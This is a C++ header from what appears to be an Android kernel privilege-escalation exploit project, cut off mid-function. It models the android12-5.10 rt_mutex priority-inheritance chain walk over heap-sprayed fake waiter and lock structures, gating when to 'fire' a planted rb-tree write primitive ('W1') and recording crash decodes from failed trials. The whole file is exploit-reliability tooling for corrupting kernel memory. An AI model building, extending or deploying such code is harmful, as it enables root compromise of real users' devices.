// pass6.9 (DIAGNOSIS14): walk-replay - a deterministic replay of the REAL
// android12-5.10 rt_mutex_adjust_prio_chain (/tmp/glk-src/aosp510/kernel/
// locking/rtmutex.c) over a memory model built from the gl-trace's planted
// pointers + HEXMAP page bytes + the kernel-image range.
//
// Memory model classes (per address):
//   Bytes   - our spray/deposit bytes (contents known). Following a pointer
//             loaded from here is safe: we control the continuation.
//   Image   - kernel image range (readable, contents unknown-but-fixed).
//             A load is "image"; a dereference that then indexes FURTHER into
//             that value is UNSAFE (image-indexed) - we cannot predict where an
//             image pointer (task->sched_class, etc.) points.
//   Unknown - anything else. A load is UNSAFE (unknown).
//   User    - a user-space address. A load is UNSAFE (user).
//
// Every load is an explicit step with an rtmutex.c source-line citation. The
// first load that is unsafe (or that follows an image-unknown value) is the
// finding. Verdict.safe == true => walk-safe.
//
// The model is ALLOCATION-FREE on the verdict path (const char* field/src/why;
// step recording is toggleable) so the SAME code runs inside the consumer's
// zero-syscall critical section as the on-device pre-fire gate (Part 3).
#ifndef GHOSTLOCK_RACE_WALK_REPLAY_HPP
#define GHOSTLOCK_RACE_WALK_REPLAY_HPP

#include <cstddef>
#include <cstdint>
#include <cstdio>
#include <cstring>

#include "attack/write_guard.hpp"
#include "memory/payload_builder.h"

namespace ghostlock::walkreplay {

    /* struct rt_mutex { wait_lock +0x00, waiters.rb_node +0x08,
     * waiters.rb_leftmost +0x10, owner +0x18 } (non-debug, 5.10). */
    inline constexpr std::size_t kLockWaitLock = 0x00;
    inline constexpr std::size_t kLockRoot = 0x08;
    inline constexpr std::size_t kLockLeftmost = 0x10;
    inline constexpr std::size_t kLockOwner = 0x18;

    /* struct rt_mutex_waiter { tree_entry +0x00 (__rb_parent_color +0x00,
     * rb_right +0x08, rb_left +0x10), pi_tree_entry +0x18, task +0x30,
     * lock +0x38, prio +0x40, deadline +0x48 }. */
    inline constexpr std::size_t kWParentColor = 0x00;
    inline constexpr std::size_t kWRight = 0x08;
    inline constexpr std::size_t kWLeft = 0x10;
    inline constexpr std::size_t kWTask = 0x30;
    inline constexpr std::size_t kWLock = 0x38;
    inline constexpr std::size_t kWPrio = 0x40;
    inline constexpr std::size_t kWDeadline = 0x48;

    /* struct task_struct offsets (android12-5.10 msm; the values the walk
     * dereferences). pi_lock/pi_blocked_on/prio from runtime_struct_offsets.h
     * defaults; sched_class near the top; state at 0x00. */
    inline constexpr std::size_t kTState = 0x00;
    inline constexpr std::size_t kTSchedClass = 0x18;
    inline constexpr std::size_t kTPrio = 0x94;
    inline constexpr std::size_t kTDlDeadline = 0xA8;
    inline constexpr std::size_t kTPiLock = 0x9EC;
    inline constexpr std::size_t kTPiBlockedOn = 0xA18;
    /* pass10 (DIAGNOSIS22): pi_waiters.rb_root.rb_node head offset - mirrors
     * runtime_struct_offsets.h fake_task_pi_waiters_off() (fallback 0xA00;
     * sched.h:1029 rb_root_cached = {rb_root{rb_node}, rb_leftmost}, so the
     * rb_node head sits exactly at the pi_waiters offset). Not consumed by
     * full_chain_gate (page-side walker); the task-side seam takes it as data. */
    inline constexpr std::size_t kTPiWaiters = 0xA00;

    enum class Klass : std::uint8_t { Bytes, Image, Unknown, User, RealTask };
    enum class Prov : std::uint8_t {
        Known,      /* loaded from Bytes/RealTask (or a constant) - safe to follow */
        ImageVal,   /* loaded from Image - following is UNSAFE (image-indexed) */
        UnknownVal, /* loaded from Unknown - already unsafe */
        UserVal     /* loaded from User - already unsafe */
    };

    /* pass7.2 (DIAGNOSIS17): walk-phase tag. Main = the rt_mutex_adjust_prio_chain
     * body ([1]-[9] requeue walk, owner hop, enqueue descent, the top_waiter->task
     * hop). WakeContinuation = everything recorded inside wake_up_process() - the
     * rtmutex.c:703-704 wake fired by a leftmost insert: try_to_wake_up reads
     * p->state, locks p->pi_lock, follows p->sched_class and indexes
     * sched_class->enqueue_task. The tag lets predeposit_prio_veto downgrade
     * exactly that closure (ANY field, ANY why) on a baseline prio word, instead
     * of a single hard-coded signature - pass7.1's signature whitelist missed the
     * device shape (DIAGNOSIS17 §2: 12/12 arms died at wake_task->pi_lock). */
    enum class WalkPhase : std::uint8_t { Main, WakeContinuation };

    struct Loaded {
        std::uint64_t value = 0;
        Prov prov = Prov::Known;
        bool ok = true;
    };

    struct Step {
        const char *field;
        const char *src;
        std::uint64_t va;
        std::uint64_t val;
        const char *status;
    };

    struct Region {
        std::uint64_t lo = 0;
        std::uint64_t hi = 0;
        Klass k = Klass::Unknown;
        const std::uint8_t *bytes = nullptr; /* valid only for Bytes/RealTask */
        std::size_t len = 0;
    };

    /* A fixed-capacity memory model (no heap on the verdict path). Regions are
     * described by pointer+length into caller-owned buffers. */
    struct Mem {
        static constexpr std::size_t kMaxRegions = 12;
        static constexpr std::size_t kMaxSteps = 64;

        Region regions[kMaxRegions];
        std::size_t nregions = 0;
        Step steps[kMaxSteps];
        std::size_t nsteps = 0;
        bool record = true;      /* false => do not fill `steps` (on-device) */
        bool unsafe = false;
        WalkPhase phase = WalkPhase::Main; /* current recording phase (pass7.2) */
        const char *unsafe_field = nullptr;
        const char *unsafe_src = nullptr;
        const char *unsafe_why = nullptr;
        WalkPhase unsafe_phase = WalkPhase::Main; /* phase at the first finding */
        std::uint64_t unsafe_va = 0;
        std::uint64_t unsafe_val = 0;

        void add_region(std::uint64_t lo, std::uint64_t hi, Klass k,
                        const std::uint8_t *data, std::size_t n) {
            if (nregions >= kMaxRegions) return;
            regions[nregions++] = Region{lo, hi, k, data, n};
        }

        const Region *find(std::uint64_t va) const {
            /* Overlay semantics: the LAST matching region wins, so a small
             * Unknown region (a recycled lock header) can shadow a Bytes page. */
            const Region *hit = nullptr;
            for (std::size_t i = 0; i < nregions; i++)
                if (va >= regions[i].lo && va < regions[i].hi) hit = &regions[i];
            return hit;
        }

        void record_step(const char *field, const char *src, std::uint64_t va,
                         std::uint64_t val, const char *status,
                         const char *why) {
            if (record && nsteps < kMaxSteps)
                steps[nsteps++] = Step{field, src, va, val, status};
            if (why != nullptr && !unsafe) {
                unsafe = true;
                unsafe_field = field;
                unsafe_src = src;
                unsafe_why = why;
                unsafe_phase = phase;
                unsafe_va = va;
                unsafe_val = val;
            }
        }

        /* Load 8 bytes at base+off where `base` has provenance `bp`. */
        Loaded load(std::uint64_t base, Prov bp, std::int64_t off,
                    const char *field, const char *src) {
            const std::uint64_t va =
                    base + static_cast<std::uint64_t>(off < 0 ? -off : off);
            if (bp == Prov::ImageVal) {
                record_step(field, src, va, 0, "unsafe:image-indexed",
                            "image-indexed");
                return {0, Prov::ImageVal, false};
            }
            if (bp == Prov::UnknownVal || bp == Prov::UserVal) {
                record_step(field, src, va, 0, "unsafe:unknown", "unknown");
                return {0, bp, false};
            }
            const Region *r = find(va);
            if (!r) {
                if ((va >> 48) == 0) {
                    record_step(field, src, va, 0, "unsafe:user", "user");
                    return {0, Prov::UserVal, false};
                }
                record_step(field, src, va, 0, "unsafe:unknown", "unknown");
                return {0, Prov::UnknownVal, false};
            }
            if (r->k == Klass::Unknown || r->k == Klass::User) {
                record_step(field, src, va, 0,
                            r->k == Klass::User ? "unsafe:user" : "unsafe:unknown",
                            r->k == Klass::User ? "user" : "unknown");
                return {0,
                        r->k == Klass::User ? Prov::UserVal : Prov::UnknownVal,
                        false};
            }
            if (r->k == Klass::Image) {
                record_step(field, src, va, 0, "image", nullptr);
                return {0, Prov::ImageVal, true};
            }
            std::uint64_t v = 0;
            const std::uint64_t rel = va - r->lo;
            if (r->bytes && rel + 8 <= r->len) std::memcpy(&v, r->bytes + rel, 8);
            record_step(field, src, va, v, "ok", nullptr);
            return {v, Prov::Known, true};
        }

        bool store(std::uint64_t va, std::uint64_t val, const char *field,
                   const char *src) {
            Region *r = nullptr;
            for (std::size_t i = 0; i < nregions; i++)
                if (va >= regions[i].lo && va < regions[i].hi) { r = &regions[i]; break; }
            if (!r) {
                if ((va >> 48) == 0) {
                    record_step(field, src, va, val, "unsafe:user", "user");
                    return false;
                }
                record_step(field, src, va, val, "unsafe:unknown", "unknown");
                return false;
            }
            if (r->k == Klass::Unknown || r->k == Klass::User) {
                record_step(field, src, va, val,
                            r->k == Klass::User ? "unsafe:user" : "unsafe:unknown",
                            r->k == Klass::User ? "user" : "unknown");
                return false;
            }
            if (r->k == Klass::Image) {
                record_step(field, src, va, val, "ok", nullptr); /* W1 goal */
                return true;
            }
            const std::uint64_t rel = va - r->lo;
            if (r->bytes && rel + 8 <= r->len)
                std::memcpy(const_cast<std::uint8_t *>(r->bytes) + rel, &val, 8);
            record_step(field, src, va, val, "ok", nullptr);
            return true;
        }
    };

    inline std::uint64_t rb_parent(std::uint64_t pc) { return pc & ~3ULL; }

    /* __rb_erase_augmented case-2 (node has only a left child) - the W1 write.
     * rbtree_augmented.h:198-290. */
    inline void rb_erase_case2(Mem &m, std::uint64_t node, std::uint64_t root,
                               const char *src) {
        Loaded np = m.load(node, Prov::Known, kWParentColor,
                           "tree_entry.__rb_parent_color", src);
        Loaded nr = m.load(node, Prov::Known, kWRight, "tree_entry.rb_right", src);
        Loaded nl = m.load(node, Prov::Known, kWLeft, "tree_entry.rb_left", src);
        const std::uint64_t child = nr.value;
        const std::uint64_t tmp = nl.value;
        const std::uint64_t pc = np.value;
        if (tmp != 0 && child == 0) {
            m.store(tmp, pc, "W1:tmp->__rb_parent_color", src);
            const std::uint64_t parent = rb_parent(pc);
            if (parent != 0) {
                Loaded pl = m.load(parent, np.prov, 0x10, "parent->rb_left", src);
                if (pl.ok && pl.value == node)
                    m.store(parent + 0x10, tmp, "parent->rb_left", src);
                else
                    m.store(parent + 0x08, tmp, "parent->rb_right", src);
            } else {
                m.store(root, tmp, "root->rb_node", src);
            }
        }
    }

    /* rt_mutex_top_waiter (rtmutex_common.h:53-62). Empty cache => NULL. */
    inline Loaded rt_mutex_top_waiter(Mem &m, std::uint64_t lock,
                                      const char *src) {
        Loaded lm = m.load(lock, Prov::Known, kLockLeftmost,
                           "lock->waiters.rb_leftmost", src);
        if (!lm.ok || lm.value == 0) return {0, Prov::Known, true};
        Loaded wl = m.load(lm.value, lm.prov, kWLock, "top_waiter->lock", src);
        return {lm.value, lm.prov, lm.ok && wl.ok};
    }

    /* rt_mutex_enqueue (rtmutex.c:272-292). Returns true iff the requeued
     * waiter landed as the NEW rb_leftmost (=> the [703] wake fires). */
    inline bool rt_mutex_enqueue(Mem &m, std::uint64_t lock,
                                 std::uint64_t waiter, std::uint64_t waiter_prio,
                                 const char *src) {
        Loaded link = m.load(lock, Prov::Known, kLockRoot,
                             "lock->waiters.rb_node", src);
        std::uint64_t parent = 0;
        std::uint64_t cur = link.value;
        Prov curp = link.prov;
        bool leftmost = true;
        int guard = 0;
        while (cur != 0 && guard++ < 8) {
            parent = cur;
            Loaded ep = m.load(cur, curp, kWPrio, "entry->prio", src);
            if (!ep.ok) return leftmost;
            if (static_cast<std::int32_t>(waiter_prio) <
                static_cast<std::int32_t>(ep.value)) {
                Loaded el = m.load(cur, curp, kWLeft, "parent->rb_left", src);
                cur = el.value; curp = el.prov;
            } else {
                Loaded er = m.load(cur, curp, kWRight, "parent->rb_right", src);
                cur = er.value; curp = er.prov;
                leftmost = false;
            }
        }
        m.store(waiter + kWParentColor, parent, "waiter->tree_entry.parent", src);
        m.store(waiter + kWRight, 0, "waiter->tree_entry.rb_right", src);
        m.store(waiter + kWLeft, 0, "waiter->tree_entry.rb_left", src);
        if (leftmost) m.store(lock + kLockLeftmost, waiter,
                              "lock->waiters.rb_leftmost", src);
        return leftmost;
    }

    /* try_to_wake_up / wake_up_process continuation (kernel/sched/core.c). The
     * walk calls wake_up_process(rt_mutex_top_waiter(lock)->task) at rtmutex.c:704.
     * try_to_wake_up reads p->state, locks p->pi_lock, then follows
     * p->sched_class->enqueue_task - a second-level image-indexed deref. */
    inline void wake_up_process(Mem &m, std::uint64_t p, Prov pp,
                                const char *src) {
        if (p == 0) return;
        Loaded st = m.load(p, pp, kTState, "wake_task->state", src);
        if (!st.ok) return;
        Loaded pl = m.load(p, pp, kTPiLock, "wake_task->pi_lock", src);
        if (!pl.ok) return;
        Loaded sc = m.load(p, pp, kTSchedClass, "wake_task->sched_class", src);
        if (!sc.ok) return;
        /* sched_class->enqueue_task - indexing further into an image-unknown
         * (or unknown) sched_class pointer is the terminal unsafe deref. */
        if (sc.prov == Prov::ImageVal) {
            m.record_step("sched_class->enqueue_task", src, sc.value + 0x00, 0,
                          "unsafe:image-indexed", "image-indexed");
        } else if (sc.prov == Prov::Known && sc.value != 0) {
            (void) m.load(sc.value, sc.prov, 0x00, "sched_class->enqueue_task", src);
        }
    }

    /* task_blocked_on_lock (rtmutex.c:380-383). */
    inline Loaded task_blocked_on_lock(Mem &m, std::uint64_t task, Prov tp,
                                       const char *src) {
        Loaded bo = m.load(task, tp, kTPiBlockedOn, "task->pi_blocked_on", src);
        if (!bo.ok || bo.value == 0) return {0, Prov::Known, true};
        Loaded lk = m.load(bo.value, bo.prov, kWLock, "pi_blocked_on->lock", src);
        return {lk.value, lk.prov, lk.ok};
    }

    struct Verdict {
        bool safe = true;
        const char *field = nullptr;
        const char *src = nullptr;
        const char *why = nullptr;
        std::uint64_t va = 0;
        std::uint64_t val = 0;
        std::size_t nsteps = 0;
        /* pass7.2 (DIAGNOSIS17): which walk path recorded the finding -
         * Main (chain body / enqueue descent) or WakeContinuation (the
         * rtmutex.c:703-704 wake closure). Only meaningful when !safe. */
        WalkPhase phase = WalkPhase::Main;
    };

    /* Replay rt_mutex_adjust_prio_chain (rtmutex.c:448-794) + entry
     * rt_mutex_adjust_pi (1130-1151) for the requeue-trigger path. Models the
     * [1]-[9] requeue walk AND the [10]-[13] owner hop (owner != 0) AND the
     * goto-again continuation. `top_task` == task (RT_MUTEX_MIN_CHAINWALK). */
    inline Verdict replay(Mem &m, std::uint64_t task, std::uint64_t top_task) {
        const char *s1136 = "rtmutex.c:1136";
        const char *s1138 = "rtmutex.c:1138";
        const char *s537 = "rtmutex.c:537";
        const char *s579 = "rtmutex.c:579";
        const char *s600 = "rtmutex.c:600";
        const char *s660 = "rtmutex.c:660";
        const char *s663 = "rtmutex.c:663";
        const char *s681 = "rtmutex.c:681";
        const char *s682 = "rtmutex.c:682";
        const char *s684 = "rtmutex.c:684";
        const char *s697 = "rtmutex.c:697";
        const char *s703 = "rtmutex.c:703";
        const char *s704 = "rtmutex.c:704";
        const char *s711 = "rtmutex.c:711";
        const char *s757 = "rtmutex.c:757";
        const char *s762 = "rtmutex.c:762";

        const auto finalize = [&m]() {
            Verdict r;
            r.nsteps = m.nsteps;
            if (m.unsafe) {
                r.safe = false;
                r.field = m.unsafe_field;
                r.src = m.unsafe_src;
                r.why = m.unsafe_why;
                r.phase = m.unsafe_phase;
                r.va = m.unsafe_va;
                r.val = m.unsafe_val;
            }
            return r;
        };

        /* [entry] rt_mutex_adjust_pi. */
        Loaded pi_lock = m.load(task, Prov::Known, kTPiLock, "task->pi_lock", s1136);
        if (!pi_lock.ok) return finalize();
        Loaded bo = m.load(task, Prov::Known, kTPiBlockedOn, "task->pi_blocked_on", s1138);
        if (!bo.ok) return finalize();
        std::uint64_t waiter = bo.value;
        Prov waiter_prov = bo.prov;
        if (waiter == 0) return finalize(); /* early exit [3] */

        /* The walk body. Walks at most 2 chain iterations (the requeue path
         * plus one goto-again owner continuation). */
        std::uint64_t cur_task = task;
        Prov cur_task_prov = Prov::Known;
        int iter = 0;
        while (iter++ < 2) {
            /* [4] lock = waiter->lock */
            Loaded wl = m.load(waiter, waiter_prov, kWLock, "waiter->lock", s537);
            if (!wl.ok) return finalize();
            std::uint64_t lock = wl.value;
            Prov lock_prov = wl.prov;
            if (lock == 0) return finalize();
            /* [5] trylock lock->wait_lock */
            Loaded wlock = m.load(lock, lock_prov, kLockWaitLock, "lock->wait_lock", s579);
            if (!wlock.ok) return finalize();
            /* [6] EDEADLK */
            Loaded ow = m.load(lock, lock_prov, kLockOwner, "lock->owner", s600);
            if (!ow.ok) return finalize();
            if (ow.value == top_task) return finalize();
            /* [660] prerequeue_top_waiter */
            Loaded pre = rt_mutex_top_waiter(m, lock, s660);
            if (!pre.ok) return finalize();
            /* [663] rt_mutex_dequeue -> THE W1 WRITE */
            rb_erase_case2(m, waiter, lock + kLockRoot, s663);
            if (m.unsafe) return finalize();
            /* [681-682] waiter->prio = task->prio; waiter->deadline = task->dl.deadline */
            Loaded tp = m.load(cur_task, cur_task_prov, kTPrio, "task->prio", s681);
            if (!tp.ok) return finalize();
            Loaded td = m.load(cur_task, cur_task_prov, kTDlDeadline, "task->dl.deadline", s682);
            if (!td.ok) return finalize();
            m.store(waiter + kWPrio, tp.value, "waiter->prio", s681);
            m.store(waiter + kWDeadline, td.value, "waiter->deadline", s682);
            /* [684] rt_mutex_enqueue - returns leftmost-insert? */
            bool now_leftmost = rt_mutex_enqueue(m, lock, waiter, tp.value, s684);
            if (m.unsafe) return finalize();
            /* [9] if (!rt_mutex_owner(lock)) { wake-if-top-changed; exit } */
            Loaded ow2 = m.load(lock, lock_prov, kLockOwner, "lock->owner", s697);
            if (!ow2.ok) return finalize();
            if (ow2.value == 0) {
                Loaded post = rt_mutex_top_waiter(m, lock, s703);
                if (!post.ok) return finalize();
                if (pre.value != post.value && post.value != 0) {
                    /* wake_up_process(rt_mutex_top_waiter(lock)->task) */
                    Loaded wt = m.load(post.value, post.prov, kWTask,
                                       "top_waiter->task", s704);
                    if (!wt.ok) return finalize();
                    /* pass7.2 (DIAGNOSIS17): tag the WAKE CONTINUATION - every
                     * step recorded inside wake_up_process belongs to the
                     * rtmutex.c:703-704 try_to_wake_up chain, the closure
                     * predeposit_prio_veto downgrades as a whole on a baseline
                     * prio word. top_waiter->task above stays Main: it selects
                     * WHICH task gets woken; it is not part of the wake deref
                     * closure (DIAGNOSIS17 §3 boundary). */
                    m.phase = WalkPhase::WakeContinuation;
                    wake_up_process(m, wt.value, wt.prov, s704);
                    m.phase = WalkPhase::Main;
                    if (m.unsafe) return finalize();
                }
                (void) now_leftmost;
                return finalize(); /* return 0 */
            }
            /* [10]-[13] owner hop (owner != 0) -> goto again */
            std::uint64_t owner = ow2.value;
            Prov owner_prov = ow2.prov;
            Loaded opil = m.load(owner, owner_prov, kTPiLock, "owner->pi_lock", s711);
            if (!opil.ok) return finalize();
            /* [11] pi_waiters dequeue/enqueue + rt_mutex_adjust_prio */
            Loaded top = rt_mutex_top_waiter(m, lock, s762);
            if (!top.ok) return finalize();
            Loaded obl = task_blocked_on_lock(m, owner, owner_prov, s757);
            if (!obl.ok) return finalize();
            /* continue the chain (goto again) with the owner as the next task */
            cur_task = owner;
            cur_task_prov = owner_prov;
            waiter = (top.value != 0) ? top.value : waiter;
            if (obl.value == 0) return finalize(); /* no next_lock -> out_put_task */
        }
        return finalize();
    }

    /* ---- pass7.4 (DIAGNOSIS19 §5): [7] requeue-tree coherence --------------
     * The load-only replay model cannot see the header/node MISMATCH class:
     * when the lock header's waiters.rb_root.rb_node points at bytes other
     * than the node planted for the armed slot, every kernel-side load still
     * resolves inside readable sprayed bytes (the [663] dequeue and the [684]
     * enqueue descent follow whatever the root word says), so the plain replay
     * can come back SAFE while the kernel walks a tree whose root is NOT our
     * stamped node - the exact geometry trial 72's WALKGATE never checked (it
     * armed the legacy pair; DIAGNOSIS19 §2.2). The gate identity IS the stamp
     * contract: rt_mutex_enqueue descends from lock->waiters.rb_node, so the
     * root word must equal the stamped node VA produced by the planter's single
     * geometry authority (attack::slot_geometry). Fail closed otherwise. */
    struct RequeueCoherence {
        bool coherent = false;
        const char *why = nullptr; /* non-null only when !coherent */
    };

    /* Pure verdict-layer check: header_root (the word read from the lock
     * header's +0x08) against stamped_node_va (the armed slot's planted node
     * VA). A zero/unknown stamped identity is NEVER coherent (fail closed). */
    [[nodiscard]] inline RequeueCoherence requeue_coherence(
            std::uint64_t header_root,
            std::uint64_t stamped_node_va) noexcept {
        if (stamped_node_va != 0 && header_root == stamped_node_va)
            return {true, nullptr};
        return {false, "header-node-mismatch"};
    }

    /* ---- pass8 (DIAGNOSIS20): the +0x38 readability contract --------------
     * Trial-74 oops decode: the fatal load is LDR x9,[x8,#0x38] - the
     * waiter->lock word (struct rt_mutex_waiter lock@0x38,
     * /tmp/glk-src/v510236_rtmutex_common.h:31) that rtmutex.c:537 compares
     * (chain-change check), :579 follows ([4] next lock) and that
     * rt_mutex_top_waiter's BUG_ON(w->lock == lock)
     * (v510236_rtmutex_common.h:60) loads for every top-waiter candidate. The
     * faulting base was a dangling/planted object whose +0x38 target was NOT a
     * readable owned page (slab-freelist-class garbage VA; the md_history
     * NULL-deref/garbage-VA family). The planter stamps every node's +0x38
     * with its own lock VA (memory/payload_builder.cpp build_rt_mutex_waiter_node
     * +0x38 store; support/util.cpp W0/slot plants), so the contract holds AT
     * PLANT TIME; what nothing checked before pass8 was that the word STILL
     * resolves inside the owned spray extent at FIRE time - a stamp-to-fire
     * recycle/overwrite leaves the walk following a foreign pointer. This pure
     * verdict layer makes the contract enforceable host-side and on-device:
     * the +0x38 target must be a nonzero VA inside [owned_lo, owned_hi) - the
     * sprayed chunk image the plant occupies. Fail closed: a zero target and
     * an unset/empty extent are NEVER ok. */
    struct Plus38Readability {
        bool ok = false;
        const char *why = nullptr; /* non-null only when !ok */
    };

    [[nodiscard]] inline Plus38Readability plus38_readability(
            std::uint64_t plus38_target,
            std::uint64_t owned_lo, std::uint64_t owned_hi) noexcept {
        if (owned_hi <= owned_lo) return {false, "plus38-no-range"};
        if (plus38_target == 0) return {false, "plus38-null"};
        if (plus38_target < owned_lo || plus38_target >= owned_hi)
            return {false, "plus38-outside-owned"};
        return {true, nullptr};
    }

    /* ---- pass9 (DIAGNOSIS21): the full-chain containment gate -------------
     * Trial 75: BOTH eager DIAGNOSIS20 single-hop +0x38 stamps returned
     * verdict=ok, yet the sched_setattr-driven rt_mutex_adjust_prio_chain
     * still panicked at the trial-74 death point (pc rt_mutex_adjust_prio_chain
     * +0x3f0, fault LDR x9,[x8,#0x38] with x8=0x5dd7376720 - a
     * slab-freelist-class garbage VA used as an OBJECT BASE). Root cause: the
     * kernel walk follows MULTIPLE hops (lock -> owner task -> the task's PI
     * wait list -> each waiter -> waiter->lock -> ...), and pass 8 gated only
     * hop 1 (the arm node's own +0x38). A garbage word at depth N replays
     * SAFE through the single-hop contract while the kernel dereferences it
     * at depth N. This layer walks the WHOLE chain the kernel will traverse
     * over the planted structure, with the SAME field offsets the kernel uses
     * (the constants above).
     *
     * Hop vocabulary (field token -> kernel word):
     *   owner    lock->owner              +0x18   (rtmutex.c:600 compare,
     *          :697 clean-exit test)      the owner TASK pointer
     *   pi_lock  task->pi_blocked_on      +0xA18  head of the task's PI wait
     *          list - task_blocked_on_lock (rtmutex.c:757); the chain's next
     *          WAITER rides this word
     *   next     waiter->tree_entry.rb_right +0x08 ([684] enqueue descent,
     *          right branch; also the [663] erase relink sibling)
     *   prev     waiter->tree_entry.rb_left  +0x10 ([684] enqueue descent,
     *          left branch)
     *   plus38   waiter->lock             +0x38   (rtmutex.c:537 compare /
     *          :579 follow + the top_waiter BUG_ON load,
     *          v510236_rtmutex_common.h:60) - the pass8 contract, enforced at
     *          EVERY depth now
     *   cycle    a revisit of an already-visited object (see self-edge below)
     *   bound    the hard cap on visited objects / iterations reached
     *          (defensive fail-closed)
     *   entry    the walk handoff identity itself is not a planted VA
     *   chunk    the page buffer is absent (existing WALKGATE convention)
     *
     * Containment rule: every pointer VALUE along the chain must be nonzero
     * and land in [owned_lo, owned_hi) - the sprayed chunk image the plant
     * occupies - or in the optional image-task whitelist [wl_lo, wl_hi). Zero
     * is a CLEAN TERMINUS exactly where the kernel stops there:
     *   owner == 0           -> rtmutex.c:697 return 0 (production geometry:
     *                          every planted header stamps owner=0, util.cpp
     *                          legacy_header / payload_builder header build)
     *   pi_blocked_on == 0   -> [13] no next_lock -> out_put_task exit
     *   next/prev == 0       -> legitimate rb-tree LEAVES
     * plus38 == 0 FAILS CLOSED (every planted node stamps its lock VA; a zero
     * there is recycled/unplanted - the pass8 contract kept at every depth).
     * A whitelisted-image owner is an ACCEPTED TERMINUS: the kernel acquires
     * owner->pi_lock and exits at [10]-[13] with a known-empty pi_wait list -
     * nothing further is dereferenced from the planted side, and (no
     * kernel-read primitive, see below) nothing further CAN be verified.
     * __rb_parent_color is EXCLUDED from containment: it carries RB color
     * bits (the verified root encoding is the constant 1), not a raw pointer -
     * a containment test would reject the constant.
     * waiter->task (+0x30) is likewise NOT gated: its value is the live victim
     * task VA (slide_init_task, util.cpp:436) by design, it is consumed only
     * by the rtmutex.c:703-704 wake closure - governed additively by the
     * pass7.2 predeposit_prio_veto rule - and gating it would veto EVERY arm
     * (the trial 70/71 stall lesson).
     *
     * Bounds and cycles: at most kFullChainMaxNodes (16) distinct objects may
     * be visited and at most that many loop iterations run. A SELF-EDGE - a
     * link whose target lands inside the span of the object it was read from
     * ([obj, obj+0x60)) - registers NO new visit and is tolerated; it mirrors
     * the planter's own RB_CLEAR_NODE self-parent stamp (payload_builder.cpp:
     * node+0x18 == node+0x18, the RT_EMPTY_NODE early-return contract). Any
     * OTHER revisit is a CYCLE -> verdict bad, stamped with the link=cycle
     * token. A pure self-loop therefore cannot hang the gate: it burns
     * iterations until the bound fires (fail closed).
     *
     * Epistemology (unchanged from pass8 / pregate.hpp dormancy): no
     * kernel-content read primitive exists, so "readable" means "resolves
     * inside the owned extent at gate time over the page image the plant
     * occupies" - the bookkeeping/stamp contract, enforced at fire time over
     * freshly re-read words. The READER callback locates words by (object VA,
     * field offset); it MUST return false for any VA it cannot represent
     * (outside its window), and the walker fails closed there.
     *
     * Allocation-free and syscall-free on the verdict path (fixed-size visited
     * array, const char* tokens, no heap): the SAME code runs inside the
     * consumer's zero-syscall critical section as the on-device fire gate. */
    inline constexpr std::size_t kFullChainMaxNodes = 16;

    struct ChainFinding {
        const char *field = nullptr; /* vocabulary above */
        std::size_t link = 0;        /* 1-based hop index of the failed inspection */
        std::uint64_t value = 0;     /* the pointer value that failed containment */
        bool cycle = false;          /* the stamp prints link=cycle, not the number */
    };

    struct FullChainVerdict {
        bool ok = false;
        std::size_t hops = 0; /* pointer-word inspections performed (incl. the failing one) */
        std::uint64_t owned_lo = 0, owned_hi = 0; /* echoed into the stamp */
        ChainFinding fail{}; /* meaningful only when !ok */
    };

    [[nodiscard]] inline bool chain_contained(std::uint64_t v,
            std::uint64_t lo, std::uint64_t hi) noexcept {
        return v != 0 && v >= lo && v < hi;
    }

    /* Simulates rt_mutex_adjust_prio_chain over the planted structure:
     * lock -> owner(+0x18) -> task's PI wait-list head(+0xA18) -> waiter
     * words (+0x38/+0x08/+0x10) -> recurse on the reached lock, until a clean
     * terminus (owner==0 / pi_blocked_on==0 / whitelisted image owner).
     * `rd(obj_va, off, out)` returns false when the word is not representable
     * (fail closed). Bounded, cycle-checked, allocation-free. */
    template <class Reader>
    [[nodiscard]] inline FullChainVerdict full_chain_gate(
            std::uint64_t entry_lock, Reader &rd,
            std::uint64_t owned_lo, std::uint64_t owned_hi,
            std::uint64_t wl_lo = 0, std::uint64_t wl_hi = 0) noexcept {
        FullChainVerdict rv{};
        rv.owned_lo = owned_lo;
        rv.owned_hi = owned_hi;
        const bool wl_active = wl_lo != 0 && wl_hi > wl_lo;
        std::uint64_t visited[kFullChainMaxNodes] = {};
        std::size_t nvisited = 0;
        std::size_t hops = 0;
        std::size_t iter = 0;

        const auto bad = [&](const char *field, std::uint64_t value,
                             bool cycle) {
            rv.ok = false;
            rv.hops = hops;
            rv.fail.field = field;
            rv.fail.link = hops;
            rv.fail.value = value;
            rv.fail.cycle = cycle;
            return rv;
        };
        const auto seen = [&](std::uint64_t va) {
            for (std::size_t i = 0; i < nvisited; i++)
                if (visited[i] == va) return true;
            return false;
        };
        /* Self-edge tolerance: a link target landing inside the span of the
         * object it was read from registers no new visit (the planter's
         * RB_CLEAR_NODE self-parent pattern). The iteration bound caps any
         * resulting pure self-loop. */
        const auto self_edge = [](std::uint64_t obj, std::uint64_t target) {
            return target >= obj && target < obj + 0x60;
        };

        if (!chain_contained(entry_lock, owned_lo, owned_hi))
            return bad("entry", entry_lock, false);
        visited[nvisited++] = entry_lock;

        std::uint64_t lock = entry_lock;
        for (;;) {
            if (++iter > kFullChainMaxNodes)
                return bad("bound", lock, false);

            /* [A] owner hop: lock->owner (+0x18). */
            hops++;
            std::uint64_t owner = 0;
            if (!rd(lock, kLockOwner, owner))
                return bad("owner", lock + kLockOwner, false); /* window-unrepresentable */
            if (owner == 0) { /* rtmutex.c:697 clean exit */
                rv.ok = true;
                rv.hops = hops;
                return rv;
            }
            if (!chain_contained(owner, owned_lo, owned_hi)) {
                if (wl_active && owner >= wl_lo && owner < wl_hi) {
                    rv.ok = true; /* whitelisted image-task terminus */
                    rv.hops = hops;
                    return rv;
                }
                return bad("owner", owner, false);
            }
            if (nvisited >= kFullChainMaxNodes)
                return bad("bound", owner, false);
            if (seen(owner))
                return bad("owner", owner, true); /* cycle */
            visited[nvisited++] = owner;

            /* [B] PI wait-list head hop: owner->pi_blocked_on (+0xA18). */
            hops++;
            std::uint64_t blocked = 0;
            if (!rd(owner, kTPiBlockedOn, blocked))
                return bad("pi_lock", owner + kTPiBlockedOn, false);
            if (blocked == 0) { /* [13] no next_lock -> out_put_task exit */
                rv.ok = true;
                rv.hops = hops;
                return rv;
            }
            if (!chain_contained(blocked, owned_lo, owned_hi))
                return bad("pi_lock", blocked, false);
            if (nvisited >= kFullChainMaxNodes)
                return bad("bound", blocked, false);
            if (seen(blocked))
                return bad("pi_lock", blocked, true); /* cycle */
            visited[nvisited++] = blocked;

